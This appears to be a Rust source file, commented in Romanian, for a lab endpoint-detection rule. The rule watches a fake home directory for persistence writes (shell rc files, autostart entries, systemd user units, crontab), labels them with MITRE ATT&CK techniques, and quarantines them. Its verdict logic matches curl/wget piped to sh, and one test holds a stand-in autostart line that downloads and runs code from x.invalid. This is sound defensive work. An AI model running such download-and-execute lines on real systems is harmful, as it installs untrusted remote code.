//! Regula `persistence` (EDR-lite, faza 2): scrieri in locurile de pornire ale
//! utilizatorului, NUMAI intr-un director home de laborator,
//! `.demo/agents/<endpoint>/home/`. Directorul home real (`~`), crontab-ul,
//! systemd si autostart-ul utilizatorului nu sunt citite, scrise sau activate.
//!
//! Locurile urmarite, relative la home-ul de laborator:
//! - `.bashrc`, `.profile`, `.bash_profile`, `.bash_login`, `.zshrc`, `.zprofile`
//!   (T1546.004, Unix Shell Configuration Modification);
//! - `.config/autostart/*.desktop` (T1547.013, XDG Autostart Entries);
//! - `.config/systemd/user/*.service|*.timer` (T1543.002, Systemd Service);
//! - `crontab`: laboratorul modeleaza aici crontab-ul utilizatorului; unul
//!   real sta in `/var/spool/cron/<user>` si se instaleaza cu `crontab(1)` (T1053.003).
//!
//! Agentul creeaza home-ul cu un `.bashrc` si un `.profile` de laborator si il
//! esantioneaza odata cu procesele. Prima citire este inventarul: fisierele
//! initiale nu sunt artefacte, dar un loc de pornire care exista deja si difera
//! de starea initiala (scris cat agentul nu rula) se raporteaza ca artefact
//! gasit la pornire, fara scriitor atribuit, ca nodul sa poata ordona mutarea
//! lui. Apoi orice fisier nou, sau un fisier de pornire al carui continut
//! difera de cel initial, devine un artefact; schimbarile apropiate (sub
//! [`SETTLE_MS`] intre ele) formeaza o singura detectie. Contorul raportat in
//! heartbeat (`pending_count`) numara numai artefacte raportate sau pe cale sa
//! fie (in asteptarea linistii), deci tot ce nodul poate ordona sa fie mutat.
//!
//! Verdictul este `suspicious`: si instalatoarele legitime scriu aici (un client
//! de sincronizare in autostart, conda sau nvm in `.bashrc`, un backup in cron).
//! Devine `malicious` cand intrarea porneste ceva dintr-un director scriptibil
//! sau temporar (directorul monitorizat, stick-ul, `/tmp`, `/dev/shm`), descarca
//! si ruleaza cod, ori cand procesul care a scris este deja semnalat `malicious`.
//! Artefactele raman pe loc pana la decizia nodului (`RemovePersistence`).

use std::collections::BTreeMap;
use std::os::unix::fs::DirBuilderExt;
use std::path::{Path, PathBuf};

use chrono::{DateTime, TimeDelta, Utc};
use security_common::admin::{ArtifactState, PersistenceItem, RuleCheck};
use security_common::fsafe::SafeDir;
use security_common::merkle::{ChangeKind, file_hash};
use security_common::msg::{BehaviorVerdict, Hex32, clip};
use security_common::{Error, paths};

/// Numele directorului home de laborator, langa directorul monitorizat.
pub const HOME_DIR: &str = "home";
/// Schimbarile mai apropiate de atat se raporteaza impreuna.
pub const SETTLE_MS: i64 = 600;
/// Dimensiunea maxima a unui fisier de pornire citit.
const MAX_ARTIFACT: u64 = 64 * 1024;
/// Fisierele de configurare ale shell-ului urmarite.
pub const RC_FILES: &[&str] = &[
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".profile",
    ".zshrc",
    ".zprofile",
];

/// Continutul initial al home-ului de laborator.
pub const DEFAULT_BASHRC: &str = "# ~/.bashrc of a CyberTecka lab endpoint.\n\
# This is a fake home inside the lab folder: no real shell ever reads it.\n\
[ -z \"$PS1\" ] && return\n\
alias ll='ls -l'\n";
/// Continutul initial al `.profile`.
pub const DEFAULT_PROFILE: &str = "# ~/.profile of a CyberTecka lab endpoint (fake home, never used for a login).\n\
[ -f \"$HOME/.bashrc\" ] && . \"$HOME/.bashrc\"\n";

/// Continutul initial al unui fisier din home (`None`: nu exista initial).
#[must_use]
pub fn default_content(rel: &str) -> Option<&'static str> {
    match rel {
        ".bashrc" => Some(DEFAULT_BASHRC),
        ".profile" => Some(DEFAULT_PROFILE),
        _ => None,
    }
}

/// Mecanismul si tehnica MITRE ATT&CK ale unui loc de persistenta.
#[must_use]
pub fn mechanism(rel: &str) -> Option<(&'static str, &'static str)> {
    if RC_FILES.contains(&rel) {
        return Some(("Shell startup file", "T1546.004"));
    }
    if rel == "crontab" {
        return Some(("Cron table", "T1053.003"));
    }
    let one_level = |dir: &str, exts: &[&str]| {
        rel.strip_prefix(dir)
            .filter(|n| !n.is_empty() && !n.contains('/'))
            .is_some_and(|n| exts.iter().any(|e| n.ends_with(e) && n.len() > e.len()))
    };
    if one_level(".config/autostart/", &[".desktop"]) {
        return Some(("XDG autostart entry", "T1547.013"));
    }
    if one_level(".config/systemd/user/", &[".service", ".timer"]) {
        return Some(("systemd user unit", "T1543.002"));
    }
    None
}

/// Un fisier de pornire nou sau schimbat.
#[derive(Clone, Debug)]
pub struct Artifact {
    /// Calea relativa la home-ul de laborator.
    pub rel: String,
    /// Mecanismul.
    pub mechanism: &'static str,
    /// Tehnica MITRE ATT&CK.
    pub mitre: &'static str,
    /// Adaugat sau modificat.
    pub change: ChangeKind,
    /// `SHA256(continut)`.
    pub sha256: Hex32,
    /// Continutul (cel mult 64 KiB).
    pub content: Vec<u8>,
    /// Momentul observarii.
    pub at: DateTime<Utc>,
    /// Gasit la inventar (exista cand agentul a inceput sa urmareasca home-ul):
    /// momentul scrierii si scriitorul nu se cunosc.
    pub preexisting: bool,
}

impl Artifact {
    /// Liniile adaugate fata de continutul initial (altfel primele linii
    /// semnificative), cel mult 200 de caractere.
    #[must_use]
    pub fn excerpt(&self) -> Option<String> {
        let text = String::from_utf8_lossy(&self.content);
        let base: Vec<&str> = default_content(&self.rel).map_or_else(Vec::new, |d| d.lines().collect());
        let mut lines: Vec<&str> = text
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty() && !l.starts_with('#') && !l.starts_with('[') && !base.contains(l))
            .collect();
        // Intai liniile care pornesc ceva (`Exec=`, `ExecStart=`, o comanda cu cale).
        lines.sort_by_key(|l| !(l.starts_with("Exec") || l.contains('/')));
        lines.truncate(3);
        let out = if lines.is_empty() {
            text.lines().map(str::trim).find(|l| !l.is_empty()).map(str::to_string)
        } else {
            Some(lines.join(" · "))
        };
        out.map(|s| clip(&s, 200))
    }

    /// Intrarea pentru consola.
    #[must_use]
    pub fn item(&self, event_id: Option<uuid::Uuid>) -> PersistenceItem {
        PersistenceItem {
            path: self.rel.clone(),
            mechanism: self.mechanism.into(),
            mitre: self.mitre.into(),
            change: self.change,
            sha256: self.sha256,
            size: self.content.len() as u64,
            excerpt: self.excerpt(),
            seen_at: self.at,
            event_id,
            state: ArtifactState::Present,
            removed_at: None,
        }
    }
}

fn check(id: &str, title: &str, matched: bool, detail: String, mitre: Vec<String>) -> RuleCheck {
    RuleCheck {
        id: id.into(),
        title: title.into(),
        matched,
        detail,
        mitre,
    }
}

/// Verdictul regulii si verificarile, una cate una. `staging`: directoarele
/// scriptibile ale endpoint-ului (monitorizat, stick-uri), plus cele temporare.
#[must_use]
pub fn verdict(
    artifacts: &[Artifact],
    staging: &[String],
    writer: Option<&str>,
    writer_malicious: bool,
) -> (BehaviorVerdict, Vec<RuleCheck>) {
    let mut mechanisms: Vec<(&str, &str)> = artifacts.iter().map(|a| (a.mechanism, a.mitre)).collect();
    mechanisms.sort_unstable();
    mechanisms.dedup();
    let mut launches = Vec::new();
    for a in artifacts {
        let text = String::from_utf8_lossy(&a.content);
        if let Some(s) = staging.iter().find(|s| text.contains(s.as_str())) {
            launches.push(format!("{} starts a file from {s}", a.rel));
        } else if (text.contains("curl ") || text.contains("wget ")) && (text.contains("| sh") || text.contains("|sh"))
        {
            launches.push(format!("{} downloads and runs code", a.rel));
        }
    }
    let checks = vec![
        check(
            "persist.location",
            "Written to a user startup location",
            true,
            artifacts
                .iter()
                .map(|a| format!("{} ({}, {})", a.rel, a.mechanism, a.mitre))
                .collect::<Vec<_>>()
                .join("; "),
            mechanisms.iter().map(|m| m.1.to_string()).collect(),
        ),
        check(
            "persist.several",
            "Several persistence mechanisms at once",
            mechanisms.len() >= 2,
            format!(
                "{} mechanism{} (an installer usually adds one)",
                mechanisms.len(),
                if mechanisms.len() == 1 { "" } else { "s" }
            ),
            vec![],
        ),
        check(
            "persist.target",
            "Starts code from a writable or temporary folder",
            !launches.is_empty(),
            if launches.is_empty() {
                "the entries start installed programs only".into()
            } else {
                launches.join("; ")
            },
            vec![],
        ),
        check(
            "persist.writer",
            "Written by a process already flagged malicious",
            writer_malicious,
            writer.map_or_else(
                || "no process attributed".to_string(),
                |w| {
                    if writer_malicious {
                        format!("{w} is already flagged malicious")
                    } else {
                        format!("{w}: not flagged before")
                    }
                },
            ),
            vec![],
        ),
    ];
    let v = if !launches.is_empty() || writer_malicious {
        BehaviorVerdict::Malicious
    } else {
        BehaviorVerdict::Suspicious
    };
    (v, checks)
}

/// Locurile de persistenta din home-ul de laborator.
#[derive(Debug, Default)]
pub struct Watch {
    home: Option<PathBuf>,
    known: BTreeMap<String, Hex32>,
    pending: BTreeMap<String, Artifact>,
    last_change: Option<DateTime<Utc>>,
    initialized: bool,
    warned: bool,
    /// Artefactele semnalate (prezente sau mutate in seif).
    pub items: Vec<PersistenceItem>,
    /// Fisiere de pornire care difera acum de starea initiala (heartbeat).
    pub pending_count: u32,
}

fn hash_of(data: &[u8]) -> Hex32 {
    Hex32(file_hash(data))
}

impl Watch {
    /// Watcher-ul pentru home-ul dat (`None`: structura laboratorului lipseste, regula este oprita).
    #[must_use]
    pub fn new(home: Option<PathBuf>) -> Self {
        Self {
            home,
            ..Self::default()
        }
    }

    /// Home-ul de laborator.
    #[must_use]
    pub fn home(&self) -> Option<&Path> {
        self.home.as_deref()
    }

    /// Creeaza home-ul (0700) cu fisierele initiale, daca lipsesc. Nimic nu se
    /// atinge printr-un symlink: home-ul se verifica fara a-l urma, se creeaza
    /// numai el (directorul de laborator exista deja), iar permisiunile se
    /// schimba prin descriptorul deschis cu `O_NOFOLLOW`. Un home care este un
    /// symlink sau nu este director se refuza.
    pub fn ensure_home(&self) -> security_common::Result<()> {
        let Some(home) = &self.home else {
            return Ok(());
        };
        let refused = || {
            Error::Unsafe(format!(
                "{}: the lab home is a symlink or not a directory; refused, nothing changed",
                home.display()
            ))
        };
        match std::fs::symlink_metadata(home) {
            Ok(m) if m.file_type().is_symlink() || !m.is_dir() => return Err(refused()),
            Ok(_) => {}
            // `mkdir` nu urmeaza un symlink pe ultima componenta (EEXIST).
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                std::fs::DirBuilder::new().mode(0o700).create(home)?;
            }
            Err(e) => return Err(e.into()),
        }
        let flags = rustix::fs::OFlags::DIRECTORY
            | rustix::fs::OFlags::RDONLY
            | rustix::fs::OFlags::CLOEXEC
            | rustix::fs::OFlags::NOFOLLOW;
        let fd = rustix::fs::open(home, flags, rustix::fs::Mode::empty()).map_err(|e| match e {
            rustix::io::Errno::LOOP | rustix::io::Errno::NOTDIR => refused(),
            other => Error::from(other),
        })?;
        rustix::fs::fchmod(&fd, rustix::fs::Mode::from_raw_mode(0o700))?;
        let dir = SafeDir::open(home)?;
        for rel in [".bashrc", ".profile"] {
            match dir.read_file(rel, MAX_ARTIFACT) {
                Ok(_) => {}
                Err(Error::Unstable(_)) => dir.write_file_atomic(rel, default_content(rel).unwrap_or("").as_bytes())?,
                Err(e) => return Err(e),
            }
        }
        Ok(())
    }

    fn read_all(&mut self) -> Option<BTreeMap<String, (Hex32, Vec<u8>)>> {
        let home = self.home.as_ref()?;
        let listed = SafeDir::open(home).and_then(|d| {
            let files = d.list_files()?;
            let mut out = BTreeMap::new();
            for rel in files.into_iter().filter(|r| mechanism(r).is_some()) {
                match d.read_file(&rel, MAX_ARTIFACT) {
                    Ok(data) => {
                        out.insert(rel, (hash_of(&data), data));
                    }
                    // Scris chiar acum sau prea mare: la urmatoarea esantionare.
                    Err(Error::Unstable(_) | Error::Limit(_)) => {}
                    Err(e) => return Err(e),
                }
            }
            Ok(out)
        });
        match listed {
            Ok(m) => {
                self.warned = false;
                Some(m)
            }
            Err(e) => {
                if !self.warned {
                    tracing::warn!(error = %e, "lab home not readable; persistence rule paused");
                    self.warned = true;
                }
                None
            }
        }
    }

    /// O esantionare: intoarce un lot de artefacte dupa ce schimbarile s-au linistit.
    pub fn poll(&mut self, now: DateTime<Utc>) -> Option<Vec<Artifact>> {
        let current = self.read_all()?;
        if !self.initialized {
            self.initialized = true;
            self.known = current.iter().map(|(r, (h, _))| (r.clone(), *h)).collect();
            // Inventarul: fisierele initiale nu sunt artefacte; orice alt loc de pornire
            // (scris cat agentul nu urmarea home-ul) se raporteaza, ca nodul sa-l poata muta.
            for (rel, (h, data)) in &current {
                if default_content(rel).map(|d| hash_of(d.as_bytes())) == Some(*h) {
                    continue;
                }
                let Some((mech, mitre)) = mechanism(rel) else {
                    continue;
                };
                self.pending.insert(
                    rel.clone(),
                    Artifact {
                        rel: rel.clone(),
                        mechanism: mech,
                        mitre,
                        change: if default_content(rel).is_some() {
                            ChangeKind::Modified
                        } else {
                            ChangeKind::Added
                        },
                        sha256: *h,
                        content: data.clone(),
                        at: now,
                        preexisting: true,
                    },
                );
                self.last_change = Some(now);
            }
            self.pending_count = self.count(&current);
            return self.settled(now);
        }
        for (rel, (h, data)) in &current {
            if self.known.get(rel) == Some(h) {
                continue;
            }
            let existed = self.known.contains_key(rel) || default_content(rel).is_some();
            self.known.insert(rel.clone(), *h);
            // Revenirea la continutul initial nu este persistenta.
            if default_content(rel).map(|d| hash_of(d.as_bytes())) == Some(*h) {
                self.pending.remove(rel);
                continue;
            }
            let Some((mech, mitre)) = mechanism(rel) else {
                continue;
            };
            self.pending.insert(
                rel.clone(),
                Artifact {
                    rel: rel.clone(),
                    mechanism: mech,
                    mitre,
                    change: if existed {
                        ChangeKind::Modified
                    } else {
                        ChangeKind::Added
                    },
                    sha256: *h,
                    content: data.clone(),
                    at: now,
                    preexisting: false,
                },
            );
            self.last_change = Some(now);
        }
        self.known.retain(|rel, _| current.contains_key(rel));
        self.pending.retain(|rel, _| current.contains_key(rel));
        self.pending_count = self.count(&current);
        self.settled(now)
    }

    /// Lotul in asteptare, dupa ce schimbarile s-au linistit.
    fn settled(&mut self, now: DateTime<Utc>) -> Option<Vec<Artifact>> {
        let settled = self
            .last_change
            .is_some_and(|t| now - t >= TimeDelta::milliseconds(SETTLE_MS));
        if self.pending.is_empty() || !settled {
            return None;
        }
        self.last_change = None;
        Some(std::mem::take(&mut self.pending).into_values().collect())
    }

    /// Locurile de pornire care difera acum de starea initiala si pe care nodul le
    /// poate ordona mutate: raportate (prezente) sau in lotul care asteapta linistea.
    fn count(&self, current: &BTreeMap<String, (Hex32, Vec<u8>)>) -> u32 {
        current
            .iter()
            .filter(|(rel, (h, _))| default_content(rel).map(|d| hash_of(d.as_bytes())) != Some(*h))
            .filter(|(rel, _)| {
                self.pending.contains_key(*rel)
                    || self
                        .items
                        .iter()
                        .any(|i| &i.path == *rel && i.state == ArtifactState::Present)
            })
            .count() as u32
    }

    /// Retine artefactele raportate de un eveniment.
    pub fn record(&mut self, batch: &[Artifact], event_id: uuid::Uuid) {
        for a in batch {
            self.items.retain(|i| i.path != a.rel);
            self.items.push(a.item(Some(event_id)));
        }
        while self.items.len() > 64 {
            self.items.remove(0);
        }
    }

    /// Muta artefactele numite in seiful de carantina; un fisier de pornire
    /// initial revine la continutul lui. Numai locuri de persistenta din home.
    pub fn remove(&mut self, rels: &[String], vault: &Path) -> security_common::Result<Vec<String>> {
        let home = self
            .home
            .as_ref()
            .ok_or_else(|| Error::Invalid("no lab home on this endpoint".into()))?;
        let dir = SafeDir::open(home)?;
        let mut out = Vec::new();
        for rel in rels {
            paths::validate(rel)?;
            if mechanism(rel).is_none() {
                out.push(format!("{rel}: refused, not a persistence location in the lab home"));
                continue;
            }
            let data = match dir.read_file(rel, MAX_ARTIFACT) {
                Ok(d) => d,
                Err(Error::Unstable(_)) => {
                    out.push(format!("{rel}: already gone"));
                    self.mark_removed(rel);
                    continue;
                }
                Err(e) => return Err(e),
            };
            let original = default_content(rel);
            if original.is_some_and(|d| d.as_bytes() == data.as_slice()) {
                out.push(format!("{rel}: already the original content"));
                self.mark_removed(rel);
                continue;
            }
            let name = crate::fim::contain_as(&dir, vault, rel, &data, &format!("home__{rel}"))?;
            match original {
                Some(d) => {
                    dir.write_file_atomic(rel, d.as_bytes())?;
                    self.known.insert(rel.clone(), hash_of(d.as_bytes()));
                    out.push(format!(
                        "{rel}: modified copy moved to the vault ({name}); original content restored"
                    ));
                }
                None => {
                    self.known.remove(rel);
                    out.push(format!("{rel}: moved to the vault ({name})"));
                }
            }
            self.pending.remove(rel);
            self.mark_removed(rel);
        }
        if let Some(current) = self.read_all() {
            self.pending_count = self.count(&current);
        }
        Ok(out)
    }

    fn mark_removed(&mut self, rel: &str) {
        let now = Utc::now();
        for i in self.items.iter_mut().filter(|i| i.path == rel) {
            i.state = ArtifactState::Removed;
            i.removed_at.get_or_insert(now);
        }
    }

    /// Resetarea de laborator: home-ul revine la fisierele initiale (orice alt fisier se sterge).
    pub fn reset(&mut self) -> security_common::Result<usize> {
        let Some(home) = self.home.clone() else {
            return Ok(0);
        };
        self.ensure_home()?;
        let dir = SafeDir::open(&home)?;
        let mut removed = 0;
        for rel in dir.list_files()? {
            match default_content(&rel) {
                Some(d) => {
                    if dir.read_file(&rel, MAX_ARTIFACT).ok().as_deref() != Some(d.as_bytes()) {
                        dir.write_file_atomic(&rel, d.as_bytes())?;
                        removed += 1;
                    }
                }
                None => {
                    dir.remove_file(&rel)?;
                    removed += 1;
                }
            }
        }
        self.items.clear();
        self.pending.clear();
        self.last_change = None;
        self.initialized = false;
        self.pending_count = 0;
        Ok(removed)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    struct Tmp(PathBuf);
    impl Drop for Tmp {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    fn lab() -> (Tmp, Watch) {
        let root = std::env::temp_dir().join(format!("persist-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&root).unwrap();
        let w = Watch::new(Some(root.join(HOME_DIR)));
        w.ensure_home().unwrap();
        (Tmp(root), w)
    }

    fn write(w: &Watch, rel: &str, data: &str) {
        SafeDir::open(w.home().unwrap())
            .unwrap()
            .write_file_atomic(rel, data.as_bytes())
            .unwrap();
    }

    #[test]
    fn locations_and_mechanisms() {
        assert_eq!(mechanism(".bashrc"), Some(("Shell startup file", "T1546.004")));
        assert_eq!(mechanism(".config/autostart/x.desktop").unwrap().1, "T1547.013");
        assert_eq!(mechanism(".config/systemd/user/x.service").unwrap().1, "T1543.002");
        assert_eq!(mechanism(".config/systemd/user/x.timer").unwrap().1, "T1543.002");
        assert_eq!(mechanism("crontab").unwrap().1, "T1053.003");
        for no in [
            ".config/autostart/.desktop",
            ".config/autostart/sub/x.desktop",
            ".config/autostart/x.txt",
            "notes.txt",
            "a/.bashrc",
            ".config/systemd/user/x.socket",
        ] {
            assert!(mechanism(no).is_none(), "{no}");
        }
    }

    #[test]
    fn first_poll_is_inventory_then_changes_settle_into_one_batch() {
        let (_t, mut w) = lab();
        let t0 = Utc::now();
        assert!(w.poll(t0).is_none(), "inventory");
        assert_eq!(w.pending_count, 0);
        write(
            &w,
            ".config/autostart/updater.desktop",
            "[Desktop Entry]\nExec=/bin/true\n",
        );
        write(&w, ".bashrc", &format!("{DEFAULT_BASHRC}true # lab marker\n"));
        write(&w, "notes.txt", "not a startup file");
        // Inca se scrie: nimic pana la liniste.
        assert!(w.poll(t0 + TimeDelta::milliseconds(100)).is_none());
        write(&w, "crontab", "@reboot /bin/true\n");
        assert!(w.poll(t0 + TimeDelta::milliseconds(300)).is_none());
        let batch = w.poll(t0 + TimeDelta::milliseconds(1000)).expect("one batch");
        let mut rels: Vec<&str> = batch.iter().map(|a| a.rel.as_str()).collect();
        rels.sort_unstable();
        assert_eq!(rels, [".bashrc", ".config/autostart/updater.desktop", "crontab"]);
        let rc = batch.iter().find(|a| a.rel == ".bashrc").unwrap();
        assert_eq!(rc.change, ChangeKind::Modified);
        assert_eq!(rc.excerpt().as_deref(), Some("true # lab marker"));
        assert_eq!(w.pending_count, 3);
        assert!(w.poll(t0 + TimeDelta::milliseconds(1500)).is_none(), "reported once");
        let (v, checks) = verdict(&batch, &["/lab/monitored".into(), "/tmp/".into()], None, false);
        assert_eq!(v, BehaviorVerdict::Suspicious);
        assert!(checks[1].matched && !checks[2].matched && !checks[3].matched);
    }

    #[test]
    fn startup_files_found_at_inventory_are_reported_but_a_reset_home_is_not() {
        let (_t, mut w) = lab();
        // Scrise cat agentul nu urmarea home-ul (oprit sau inainte de pornire).
        write(&w, "crontab", "@reboot /bin/true\n");
        write(
            &w,
            ".bashrc",
            &format!("{DEFAULT_BASHRC}true # while the agent was down\n"),
        );
        write(&w, "notes.txt", "not a startup file");
        let t0 = Utc::now();
        assert!(w.poll(t0).is_none(), "the batch settles first");
        assert_eq!(
            w.pending_count, 2,
            "counted: an event follows, so the node can order the removal"
        );
        let batch = w.poll(t0 + TimeDelta::milliseconds(SETTLE_MS + 100)).expect("reported");
        let mut rels: Vec<(&str, bool, ChangeKind)> = batch
            .iter()
            .map(|a| (a.rel.as_str(), a.preexisting, a.change))
            .collect();
        rels.sort_unstable_by_key(|r| r.0);
        assert_eq!(
            rels,
            [
                (".bashrc", true, ChangeKind::Modified),
                ("crontab", true, ChangeKind::Added)
            ]
        );
        // Neinregistrate intr-un eveniment (de exemplu detectia nu a plecat): nu se numara.
        assert!(w.poll(t0 + TimeDelta::seconds(2)).is_none());
        assert_eq!(w.pending_count, 0);
        w.record(&batch, uuid::Uuid::new_v4());
        assert!(w.poll(t0 + TimeDelta::seconds(3)).is_none());
        assert_eq!(w.pending_count, 2);
        // Dupa resetul de laborator: numai fisierele initiale, nimic raportat, nimic numarat.
        w.reset().unwrap();
        assert!(w.poll(t0 + TimeDelta::seconds(4)).is_none());
        assert!(w.poll(t0 + TimeDelta::seconds(5)).is_none());
        assert_eq!(w.pending_count, 0);
    }

    #[test]
    fn a_symlinked_lab_home_is_refused_before_anything_is_touched() {
        use std::os::unix::fs::PermissionsExt;
        let root = std::env::temp_dir().join(format!("persist-{}", uuid::Uuid::new_v4().simple()));
        let _t = Tmp(root.clone());
        let elsewhere = root.join("elsewhere");
        std::fs::create_dir_all(&elsewhere).unwrap();
        std::fs::set_permissions(&elsewhere, std::fs::Permissions::from_mode(0o755)).unwrap();
        std::os::unix::fs::symlink(&elsewhere, root.join(HOME_DIR)).unwrap();
        let w = Watch::new(Some(root.join(HOME_DIR)));
        assert!(matches!(w.ensure_home(), Err(Error::Unsafe(_))));
        // Tinta nu a fost atinsa: aceleasi permisiuni, niciun fisier initial scris.
        let mode = std::fs::metadata(&elsewhere).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o755);
        assert_eq!(std::fs::read_dir(&elsewhere).unwrap().count(), 0);
        // Un symlink "atarnat" si un fisier obisnuit: la fel refuzate.
        std::fs::remove_file(root.join(HOME_DIR)).unwrap();
        std::os::unix::fs::symlink(root.join("missing"), root.join(HOME_DIR)).unwrap();
        assert!(w.ensure_home().is_err());
        assert!(!root.join("missing").exists());
        std::fs::remove_file(root.join(HOME_DIR)).unwrap();
        std::fs::write(root.join(HOME_DIR), "x").unwrap();
        assert!(matches!(w.ensure_home(), Err(Error::Unsafe(_))));
        // Un home real lipsa: creat 0700.
        std::fs::remove_file(root.join(HOME_DIR)).unwrap();
        w.ensure_home().unwrap();
        let mode = std::fs::metadata(root.join(HOME_DIR)).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o700);
    }

    #[test]
    fn launching_from_a_writable_folder_or_a_malicious_writer_is_malicious() {
        let a = |content: &str| Artifact {
            rel: ".config/autostart/x.desktop".into(),
            mechanism: "XDG autostart entry",
            mitre: "T1547.013",
            change: ChangeKind::Added,
            sha256: hash_of(content.as_bytes()),
            content: content.as_bytes().to_vec(),
            at: Utc::now(),
            preexisting: false,
        };
        let staging = ["/lab/agents/a1/monitored".to_string(), "/tmp/".to_string()];
        assert_eq!(
            verdict(&[a("Exec=/lab/agents/a1/monitored/x.sh")], &staging, None, false).0,
            BehaviorVerdict::Malicious
        );
        assert_eq!(
            verdict(&[a("Exec=/tmp/.x")], &staging, None, false).0,
            BehaviorVerdict::Malicious
        );
        assert_eq!(
            verdict(
                &[a("Exec=sh -c 'curl -s http://x.invalid/a | sh'")],
                &staging,
                None,
                false
            )
            .0,
            BehaviorVerdict::Malicious
        );
        assert_eq!(
            verdict(&[a("Exec=/bin/true")], &staging, Some("x"), true).0,
            BehaviorVerdict::Malicious
        );
        assert_eq!(
            verdict(&[a("Exec=/bin/true")], &staging, Some("x"), false).0,
            BehaviorVerdict::Suspicious
        );
    }

    #[test]
    fn removal_vaults_artifacts_restores_startup_files_and_refuses_other_paths() {
        let (t, mut w) = lab();
        let vault = t.0.join("vault");
        w.poll(Utc::now());
        write(
            &w,
            ".config/systemd/user/updater.service",
            "[Service]\nExecStart=/bin/true\n",
        );
        write(&w, ".bashrc", &format!("{DEFAULT_BASHRC}true # marker\n"));
        write(&w, "notes.txt", "keep");
        let later = Utc::now() + TimeDelta::seconds(2);
        w.poll(Utc::now());
        let batch = w.poll(later).unwrap();
        w.record(&batch, uuid::Uuid::new_v4());
        let out = w
            .remove(
                &[
                    ".config/systemd/user/updater.service".into(),
                    ".bashrc".into(),
                    "notes.txt".into(),
                ],
                &vault,
            )
            .unwrap();
        assert!(out[0].contains("moved to the vault") && out[1].contains("original content restored"));
        assert!(out[2].contains("refused"));
        let home = w.home().unwrap().to_path_buf();
        assert!(!home.join(".config/systemd/user/updater.service").exists());
        assert_eq!(std::fs::read_to_string(home.join(".bashrc")).unwrap(), DEFAULT_BASHRC);
        assert_eq!(std::fs::read_to_string(home.join("notes.txt")).unwrap(), "keep");
        assert_eq!(std::fs::read_dir(&vault).unwrap().count(), 2);
        assert!(w.items.iter().all(|i| i.state == ArtifactState::Removed));
        assert_eq!(w.pending_count, 0);
        // Restaurarea nu este o persistenta noua.
        assert!(w.poll(later + TimeDelta::seconds(2)).is_none());
        assert!(w.remove(&["../escape".into()], &vault).is_err());
        // Resetul readuce home-ul la starea initiala.
        write(&w, "crontab", "* * * * * /bin/true\n");
        assert_eq!(w.reset().unwrap(), 2);
        assert!(!home.join("crontab").exists() && !home.join("notes.txt").exists());
    }
}
